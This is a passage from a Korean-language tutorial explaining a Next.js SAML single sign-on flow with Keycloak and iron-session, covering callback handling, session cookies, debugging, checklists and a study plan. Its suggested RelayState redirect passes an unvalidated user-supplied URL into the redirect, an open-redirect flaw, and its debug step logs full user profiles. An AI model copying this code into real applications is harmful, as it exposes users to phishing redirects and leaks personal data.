SESSION_MAX_AGE: 604800 (7일)
expiresAt: 1704067200000 + (604800 * 1000) = 1704672000000
→ 2024-01-08 00:00:00 (7일 후)
```

---

```typescript
// ===== 66 line: 세션 저장 =====
await session.save();
```

**설명**:
- iron-session이 세션 객체를 암호화하여 쿠키에 저장
- `Set-Cookie` 헤더 자동 생성
- 이후 요청마다 브라우저가 쿠키 자동 전송

---

```typescript
// ===== 68-76 lines: 리다이렉트 및 에러 처리 =====
// 대시보드로 리다이렉트
return NextResponse.redirect(new URL('/dashboard', env.NEXT_PUBLIC_APP_URL));
} catch (error) {
  console.error('SAML callback error:', error);
  return NextResponse.json(
    { error: 'Authentication failed' },
    { status: 500 }
  );
}
```

**설명**:
- 성공 시 `/dashboard`로 리다이렉트 (세션 쿠키 포함)
- 실패 시 500 에러 (로그 남김)

**🎯 실무 수정: RelayState로 원래 경로 복원**:
```typescript
// 1. login/route.ts에서 RelayState 설정
const originalUrl = request.nextUrl.searchParams.get('returnUrl') || '/dashboard';
const loginUrl = await saml.getAuthorizeUrlAsync(originalUrl, {}, {});

// 2. callback/route.ts에서 RelayState 읽기
const formData = await request.formData();
const samlResponse = formData.get('SAMLResponse') as string;
const relayState = formData.get('RelayState') as string;

// ... (세션 생성)

const redirectUrl = relayState || '/dashboard';
return NextResponse.redirect(new URL(redirectUrl, env.NEXT_PUBLIC_APP_URL));
```

---

### 🔧 실무 적용 가이드

#### ✅ 그대로 사용 가능한 부분
- 전체 구조 (검증 → 매핑 → 세션 생성 → 리다이렉트)
- SAML 검증 로직 (`validatePostResponseAsync`)
- 에러 핸들링 (try-catch)
- 세션 저장 (`session.save()`)

#### ⚠️ 수정이 필요한 부분

| 항목 | 현재 코드 | 수정 시나리오 |
|------|----------|---------------|
| **역할 매핑** | `admin` vs `user` | 다중 역할 (manager, analyst) |
| **필수 속성** | email만 | department, employeeId 추가 |
| **사용자 정보** | id, email, name, role | jobTitle, phone 등 추가 |
| **리다이렉트** | `/dashboard` 고정 | RelayState로 원래 경로 |

#### 📋 실무 적용 체크리스트

- [ ] IdP가 보내는 전체 속성 확인 (SAML tracer 또는 로그)
- [ ] 회사 역할 체계 정의 및 매핑 로직 구현
- [ ] 필수 속성 목록 확인 및 검증 추가
- [ ] `types/session.d.ts`에 추가 필드 정의
- [ ] 리다이렉트 경로 확인 (기본 대시보드)

---

### 🐛 디버깅 가이드

#### SAML tracer 사용법 (브라우저 확장)

**설치**:
- Chrome: "SAML-tracer" 검색
- Firefox: "SAML-tracer" 검색

**사용법**:
1. SAML tracer 실행
2. `/api/auth/login` 클릭
3. Keycloak 로그인
4. **SAML Response 탭** 클릭
5. XML Assertion 확인:
   ```xml
   <saml:Attribute Name="email">
     <saml:AttributeValue>user@example.com</saml:AttributeValue>
   </saml:Attribute>
   ```

#### IdP 속성 확인 (서버 로그)

```typescript
// callback/route.ts의 22 line 뒤에 추가
const { profile } = await saml.validatePostResponseAsync({
  SAMLResponse: samlResponse,
});

// 🔍 전체 profile 로깅
console.log('===== SAML Profile =====');
console.log(JSON.stringify(profile, null, 2));
console.log('=======================');

if (!profile) {
  return NextResponse.json(
    { error: 'Invalid SAML profile' },
    { status: 400 }
  );
}
```

**출력 예시**:
```json
{
  "nameID": "user@example.com",
  "nameIDFormat": "urn:oasis:names:tc:SAML:1.1:nameid-format:emailAddress",
  "sessionIndex": "_abc123",
  "email": "user@example.com",
  "name": "홍길동",
  "role": ["admin", "user"],
  "department": "Engineering",
  "employeeId": "EMP001"
}
```

#### 일반적인 SAML 에러 해결

| 에러 | 원인 | 해결 |
|------|------|------|
| **Invalid signature** | IdP 인증서 불일치 | `SAML_CERT_PATH` 확인, IdP에서 최신 인증서 다운로드 |
| **Assertion expired** | 시간 차이 | NTP 동기화, `acceptedClockSkewMs` 증가 |
| **Invalid audience** | `issuer` 불일치 | `.env`의 `SAML_ISSUER`와 IdP 설정 일치 확인 |
| **Missing email** | 속성 이름 다름 | SAML tracer로 실제 속성 이름 확인, `.env`의 `SAML_ATTR_EMAIL` 수정 |
| **Role always 'user'** | 역할 매핑 오류 | `attributes.role` 로그 확인, 매핑 로직 수정 |

---

## 🔄 데이터 흐름 종합

### 전체 로그인 플로우 (단계별 파일 호출)

```
┌─────────────────────────────────────────────────────────────────┐
│ 1️⃣ 사용자: GET / (처음 방문)                                     │
└───────────────────────────────┬─────────────────────────────────┘
                                │
                                ▼
┌─────────────────────────────────────────────────────────────────┐
│ 2️⃣ src/middleware.ts                                            │
│   const session = await getSession();                           │
│   → session.user 없음                                            │
│   → redirect('/api/auth/login')                                 │
└───────────────────────────────┬─────────────────────────────────┘
                                │
                                ▼
┌─────────────────────────────────────────────────────────────────┐
│ 3️⃣ src/app/api/auth/login/route.ts (생략된 파일)                 │
│   const loginUrl = await saml.getAuthorizeUrlAsync(...)         │
│   → redirect('https://keycloak.../auth?...')                    │
└───────────────────────────────┬─────────────────────────────────┘
                                │
                                ▼
┌─────────────────────────────────────────────────────────────────┐
│ 4️⃣ Keycloak IdP: SSO 로그인 화면                                 │
│   사용자 ID/PW 입력                                               │
│   → Assertion 생성 (서명)                                         │
│   → POST /api/auth/callback (SAMLResponse)                      │
└───────────────────────────────┬─────────────────────────────────┘
                                │
                                ▼
┌─────────────────────────────────────────────────────────────────┐
│ 5️⃣ src/app/api/auth/callback/route.ts                           │
│   A. validatePostResponseAsync() ← src/lib/auth/saml.ts         │
│      → profile 객체 반환                                          │
│                                                                 │
│   B. mapSAMLAttributes(profile) ← attribute-mapping.ts          │
│      → { email, name, role }                                    │
│                                                                 │
│   C. getSession() ← src/lib/auth/session.ts                     │
│      → session 객체                                              │
│                                                                 │
│   D. session.user = { id, email, name, role }                  │
│      session.saml = { sessionIndex, nameID }                    │
│      session.metadata = { loginAt, expiresAt }                  │
│      await session.save()                                       │
│      → 쿠키 생성 (nextjs_saml_session)                           │
│                                                                 │
│   E. redirect('/dashboard')                                     │
└───────────────────────────────┬─────────────────────────────────┘
                                │
                                ▼
┌─────────────────────────────────────────────────────────────────┐
│ 6️⃣ 사용자: GET /dashboard (쿠키 포함)                             │
└───────────────────────────────┬─────────────────────────────────┘
                                │
                                ▼
┌─────────────────────────────────────────────────────────────────┐
│ 7️⃣ src/middleware.ts                                            │
│   const session = await getSession();                           │
│   → session.user 존재 ✅                                         │
│   → session.metadata.expiresAt > Date.now() ✅                  │
│   → NextResponse.next() (통과)                                   │
└───────────────────────────────┬─────────────────────────────────┘
                                │
                                ▼
┌─────────────────────────────────────────────────────────────────┐
│ 8️⃣ src/app/(protected)/dashboard/page.tsx                       │
│   페이지 렌더링                                                    │
└─────────────────────────────────────────────────────────────────┘
```

### 보호된 페이지 접근 플로우

```
사용자                 middleware.ts           session.ts            Page Component
  │                         │                      │                       │
  │── GET /admin ──────────>│                      │                       │
  │                         │                      │                       │
  │                         │── getSession() ─────>│                       │
  │                         │<─ session ───────────│                       │
  │                         │                      │                       │
  │                         │ [세션 검증]           │                       │
  │                         │ ✅ user 있음          │                       │
  │                         │ ✅ 만료 안 됨         │                       │
  │                         │ ✅ role === 'admin'   │                       │
  │                         │                      │                       │
  │                         │── next() ───────────────────────────────────>│
  │<─ 페이지 렌더링 ────────────────────────────────────────────────────────│
```

### 각 단계에서의 데이터 변환

```
[IdP Assertion (XML)]
<saml:Attribute Name="email">
  <saml:AttributeValue>user@example.com</saml:AttributeValue>
</saml:Attribute>
<saml:Attribute Name="cn">
  <saml:AttributeValue>홍길동</saml:AttributeValue>
</saml:Attribute>
<saml:Attribute Name="roles">
  <saml:AttributeValue>admin</saml:AttributeValue>
</saml:Attribute>

        ↓ validatePostResponseAsync()

[Profile 객체]
{
  nameID: 'user@example.com',
  sessionIndex: '_abc123',
  email: 'user@example.com',
  cn: '홍길동',
  roles: 'admin'
}

        ↓ mapSAMLAttributes()

[Attributes 객체]
{
  email: 'user@example.com',
  name: '홍길동',
  role: 'admin'
}

        ↓ session 생성

[SessionData]
{
  user: {
    id: 'user@example.com',
    email: 'user@example.com',
    name: '홍길동',
    role: 'admin'
  },
  saml: {
    sessionIndex: '_abc123',
    nameID: 'user@example.com',
    nameIDFormat: 'urn:oasis:names:tc:SAML:1.1:nameid-format:emailAddress'
  },
  metadata: {
    loginAt: 1704067200000,
    expiresAt: 1704672000000
  }
}

        ↓ session.save()

[암호화된 쿠키]
nextjs_saml_session=Fe26.2**abc123...xyz789
(AES-256 암호화, SESSION_SECRET 사용)
```

---

## 🏢 회사 프로젝트 적용 체크리스트

### Phase 1: 환경 설정 (필수)

- [ ] **환경변수 설정** (`.env`)
  - [ ] `SESSION_SECRET` 생성 (32자 이상)
    ```bash
    openssl rand -base64 32
    ```
  - [ ] `SESSION_MAX_AGE` 회사 정책 확인 (7일? 1일?)
  - [ ] `SAML_ISSUER` 회사 SP Entity ID
  - [ ] `SAML_CALLBACK_URL` 회사 ACS URL
  - [ ] `SAML_ENTRY_POINT` 회사 IdP URL
  - [ ] IdP 인증서 다운로드 → `SAML_CERT_PATH`

### Phase 2: 역할 체계 정의

- [ ] **회사 역할 목록 작성**
  - [ ] 예: `admin`, `manager`, `analyst`, `user`
- [ ] **`src/types/session.d.ts` 수정**
  ```typescript
  role: 'admin' | 'manager' | 'analyst' | 'user';
  ```
- [ ] **역할 매핑 로직 구현** (`callback/route.ts`)
  - [ ] IdP 역할 → 우리 역할 매핑 테이블 작성
  - [ ] 기본 역할 결정 (`user`?)

### Phase 3: 속성 매핑 확인

- [ ] **IdP 속성 이름 확인** (SAML tracer 사용)
  - [ ] Email 속성 이름: `______`
  - [ ] Name 속성 이름: `______`
  - [ ] Role 속성 이름: `______`
- [ ] **`.env`에 속성 이름 설정**
  ```
  SAML_ATTR_EMAIL=email
  SAML_ATTR_NAME=cn
  SAML_ATTR_ROLE=roles
  ```
- [ ] **추가 속성 필요 시**:
  - [ ] `SAML_ATTR_DEPARTMENT`, `SAML_ATTR_EMPLOYEE_ID` 등 추가
  - [ ] `attribute-mapping.ts`에 매핑 로직 추가
  - [ ] `types/session.d.ts`에 타입 추가

### Phase 4: 경로 및 권한 설정

- [ ] **공개 경로 정의** (`middleware.ts`)
  - [ ] 홈: `/`
  - [ ] 로그인: `/login`
  - [ ] 추가: `______` (예: `/about`, `/terms`)
- [ ] **보호 경로별 권한 설정**
  - [ ] `/admin` → `admin`만
  - [ ] `/reports` → `admin`, `manager`
  - [ ] 기타: `______`
- [ ] **기본 리다이렉트 경로**
  - [ ] 로그인 후: `/dashboard` (적절한가?)
  - [ ] 권한 없을 때: `/dashboard` (적절한가?)

### Phase 5: 필수 속성 검증

- [ ] **필수 속성 목록 작성**
  - [ ] Email (기본 필수)
  - [ ] 추가: `______` (예: department, employeeId)
- [ ] **`callback/route.ts`에 검증 로직 추가**
  ```typescript
  if (!attributes.department) {
    return NextResponse.json({ error: 'Missing department' }, { status: 400 });
  }
  ```

### Phase 6: 테스트

- [ ] **로그인 플로우 테스트**
  - [ ] 일반 사용자 로그인 → role 확인
  - [ ] 관리자 로그인 → role 확인
- [ ] **권한 테스트**
  - [ ] 일반 사용자 → `/admin` 접근 → 리다이렉트 확인
  - [ ] 관리자 → `/admin` 접근 → 성공 확인
- [ ] **세션 만료 테스트**
  - [ ] 짧은 `SESSION_MAX_AGE` 설정 (60초)
  - [ ] 만료 후 자동 로그아웃 확인
- [ ] **로그아웃 테스트**
  - [ ] 로그아웃 → Keycloak 세션 삭제 확인
  - [ ] 로컬 세션 삭제 확인

---

## 📚 학습 로드맵 (1주일 집중)

### Day 1-2: middleware.ts 마스터

**목표**: 미들웨어 완전 이해

**학습 내용**:
1. Next.js 공식 문서: [Middleware](https://nextjs.org/docs/app/building-your-application/routing/middleware) 챕터
2. `middleware.ts` 라인별 분석 (이 문서)
3. 로그 추가하여 실행 흐름 확인

**실습**:
- [ ] 다양한 경로로 접근 (`/`, `/dashboard`, `/admin`, `/api/users`)
- [ ] 각 경로에서 미들웨어 로그 확인
- [ ] 세션 없이 접근 → 리다이렉트 확인
- [ ] 일반 사용자로 `/admin` → 리다이렉트 확인

**확인 문제**:
- ❓ 미들웨어는 언제 실행되는가?
- ❓ 왜 `/api/auth/*`는 미들웨어를 스킵하는가?
- ❓ `NextResponse.next()`는 무엇을 의미하는가?

---

### Day 3-4: session.ts 마스터

**목표**: 세션 관리 완전 이해

**학습 내용**:
1. iron-session 공식 문서: [GitHub](https://github.com/vvo/iron-session)
2. 쿠키 보안 개념 (httpOnly, sameSite, secure)
3. `session.ts` 라인별 분석 (이 문서)

**실습**:
- [ ] 브라우저 개발자 도구로 쿠키 확인
- [ ] 서버 로그로 세션 객체 출력
- [ ] `SESSION_MAX_AGE` 변경 (60초) → 만료 테스트
- [ ] `requireAuth()`, `requireAdmin()` 사용해보기

**확인 문제**:
- ❓ httpOnly는 왜 중요한가?
- ❓ sameSite: 'lax'는 무엇을 방어하는가?
- ❓ `getSession()`과 `requireAuth()`의 차이는?

---

### Day 5-7: callback/route.ts 마스터

**목표**: SAML 인증 플로우 완전 이해

**학습 내용**:
1. SAML 프로토콜 기초: [SAML 2.0 개요](https://en.wikipedia.org/wiki/SAML_2.0)
2. SAML tracer 설치 및 사용
3. `callback/route.ts` 라인별 분석 (이 문서)

**실습**:
- [ ] SAML tracer로 로그인 플로우 캡처
- [ ] Assertion XML 구조 확인
- [ ] `profile` 객체 로그 출력
- [ ] 역할 매핑 로직 커스터마이징
- [ ] 추가 속성 (department) 매핑 실습

**확인 문제**:
- ❓ Assertion은 무엇인가?
- ❓ 디지털 서명은 왜 필요한가?
- ❓ `sessionIndex`는 왜 저장하는가?

---

### Day 7: 전체 통합 및 복습

**목표**: 3개 파일의 상호작용 이해

**학습 내용**:
1. 데이터 흐름 종합 (이 문서)
2. 화이트보드에 플로우 그리기
3. 회사 프로젝트 적용 계획 수립

**실습**:
- [ ] 전체 로그인 플로우 순서도 그리기 (손으로)
- [ ] 각 단계에서 어떤 파일이 실행되는지 표시
- [ ] 회사 요구사항 체크리스트 작성
- [ ] 수정이 필요한 파일 목록 작성

**최종 테스트**:
- ❓ 로그인 플로우를 설명할 수 있는가? (문서 없이)
- ❓ 새로운 역할 추가 시 어떤 파일을 수정하는가?
- ❓ 세션 만료 시간을 변경하려면?

---

## 🎓 다음 단계

**이 문서를 마스터했다면**:
- ✅ TOP 3 파일의 역할과 상호작용 완전 이해
- ✅ 로그인 플로우를 머릿속으로 그릴 수 있음
- ✅ 회사 프로젝트에 필요한 수정 사항 파악 가능

**다음 학습**:
1. **`docs/top5_authentication_core.md`**:
   - `attribute-mapping.ts` 심화
   - `saml.ts` SAML 설정 완전 가이드
   - SAML 프로토콜 상세 학습

2. **`docs/top10_complete_reference.md`**:
   - 로그아웃 플로우 (SLO)
   - 프로덕션 배포 가이드
   - 고급 커스터마이징

---

## 📞 추가 리소스

### 공식 문서
- [Next.js Middleware](https://nextjs.org/docs/app/building-your-application/routing/middleware)
- [iron-session](https://github.com/vvo/iron-session)
- [node-saml](https://github.com/node-saml/node-saml)
- [SAML 2.0 스펙](http://docs.oasis-open.org/security/saml/Post2.0/sstc-saml-tech-overview-2.0.html)

### 도구
- [SAML-tracer (Chrome/Firefox)](https://addons.mozilla.org/en-US/firefox/addon/saml-tracer/)
- [SAML Response Decoder](https://www.samltool.com/decode.php)

### 커뮤니티
- [Stack Overflow - SAML 태그](https://stackoverflow.com/questions/tagged/saml)
- [Next.js Discord](https://discord.gg/nextjs)

---

**작성일**: 2024-01-29
**대상 버전**: Next.js 15+, iron-session 8+, node-saml 5+
**문서 버전**: 1.0
